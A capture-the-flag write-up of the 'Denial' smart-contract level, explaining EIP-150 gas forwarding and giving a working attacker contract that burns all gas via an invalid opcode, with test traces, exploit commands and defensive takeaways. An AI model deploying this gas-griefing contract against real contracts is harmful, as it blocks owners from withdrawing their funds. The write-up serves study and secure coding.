# 20 - Denial

## 1. Challenge Overview

- **Objective**: Prevent the `owner` (`0xA9E`) from withdrawing funds when calling `withdraw()` (tested with $\le 1,000,000$ gas).
- **Vulnerability Category**: Denial of Service (DoS) via Gas Griefing / Uncapped External `.call` & EIP-150 63/64 Gas Forwarding (SWC-126).

---

## 2. Contract Source Code

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Denial {
    address public partner;
    address public constant owner = address(0xA9E);
    uint256 timeLastWithdrawn;
    mapping(address => uint256) withdrawPartnerBalances;

    function setWithdrawPartner(address _partner) public {
        partner = _partner;
    }

    function withdraw() public {
        uint256 amountToSend = address(this).balance / 100;
        // Uncapped external call — forwards 63/64 of remaining gas!
        partner.call{value: amountToSend}("");
        payable(owner).transfer(amountToSend);
        timeLastWithdrawn = block.timestamp;
        withdrawPartnerBalances[partner] += amountToSend;
    }

    receive() external payable {}

    function contractBalance() public view returns (uint256) {
        return address(this).balance;
    }
}
```

---

## 3. Study Notes & Observations

### A. Why `revert()` Fails Here (Unlike Level 09 King)

- `Denial` ignores the `bool` return value of `partner.call{value: amountToSend}("")`.
- When `partner`'s `receive()` calls `revert()`, the EVM **refunds all unused gas** back to `Denial`, so `Denial` simply continues to `payable(owner).transfer(amountToSend)` and pays `owner`.

### B. EIP-150 (63/64 Gas Rule) & Gas Exhaustion

- Because `partner.call{value: amountToSend}("")` specifies **no gas cap**, EIP-150 forwards **63/64 (~98.4%)** of all remaining gas to `partner`.
- If `partner`'s `receive()` burns **100%** of the gas forwarded to it, `Denial` only retains **1/64** of the gas (~15,625 gas out of 1,000,000) to perform `payable(owner).transfer(amountToSend)` plus two `SSTORE` writes (`timeLastWithdrawn` and `withdrawPartnerBalances[partner]`).
- That remaining 1/64 gas is insufficient, causing the entire `withdraw()` call to revert with **`OutOfGas`**.

### C. Burning All Forwarded Gas in Solidity `0.8+`

Two reliable ways inside `receive() external payable`:

1. **`assembly { invalid() }`** (`0xfe` opcode) — immediately consumes 100% of remaining gas in the current call frame in a single instruction.
2. **`while (true) {}`** — spins until the sub-call hits `OutOfGas`, consuming 100% of forwarded gas.

> **Solidity `0.8+` note on `assert(false)`**: Pre-0.8 Solidity compiled `assert(false)` to `INVALID (0xfe)` (burning all gas). Starting in Solidity `0.8.0`, `assert(false)` compiles to `REVERT` with `Panic(0x01)`, which **refunds** unused gas and will **not** solve this level.

---

## 4. Exploit Execution & Verification

### Attacker Contract (`src/attackers/DenialAttack.sol`)

```solidity
contract DenialAttack {
    receive() external payable {
        assembly {
            invalid()
        }
    }
}
```

### Local Foundry Test (`test/20-Denial.t.sol`)

```bash
forge test --match-contract DenialTest -vvvv
```

```text
Ran 2 tests for test/20-Denial.t.sol:DenialTest
[PASS] test_InvalidOpcodeDeniesWithdrawWithOneMillionGas() (gas: 1042197)
Logs:
  Local PoC Success: withdraw() with 1,000,000 gas failed (OOG)!
[PASS] test_PlainRevertDoesNotBlockOwner() (gas: 184306)
Suite result: ok. 2 passed; 0 failed; 0 skipped; finished in 1.38ms (489.39µs CPU time)
```

Side-by-side trace comparison:

```text
// With plain revert():
├─ [83846] Denial::withdraw()
│   ├─ [162] RevertingPartner::receive{value: 10000000000000}()
│   │   └─ ← [Revert] Refunds unused gas, so Denial still pays owner!
│   ├─ [0] 0x000...0A9e::fallback{value: 10000000000000}()
│   │   └─ ← [Stop]

// With assembly { invalid() }:
├─ [1000000] Denial::withdraw()
│   ├─ [33] DenialAttack::receive{value: 10000000000000}()
│   │   └─ ← [InvalidFEOpcode] EvmError: InvalidFEOpcode
│   └─ ← [OutOfGas] EvmError: OutOfGas
```

### Live Execution (`script/20-Denial.s.sol`)

```bash
make sim LEVEL=20
make exploit LEVEL=20
```

---

## 5. Key Security Takeaways

1. **Use the Pull Payment Pattern**: Separate withdrawals for `partner` and `owner` so a malicious recipient can never grief or block another party's withdrawal.
2. **Cap gas on untrusted external calls**: If a contract must push ETH to an untrusted address inside a shared flow, specify an explicit gas stipend (e.g., `partner.call{value: amountToSend, gas: 5000}("")`) and update state before external calls (CEI).
3. **Protect configuration setters**: `setWithdrawPartner` had no `onlyOwner` guard, allowing anyone to replace `partner` with a malicious contract.
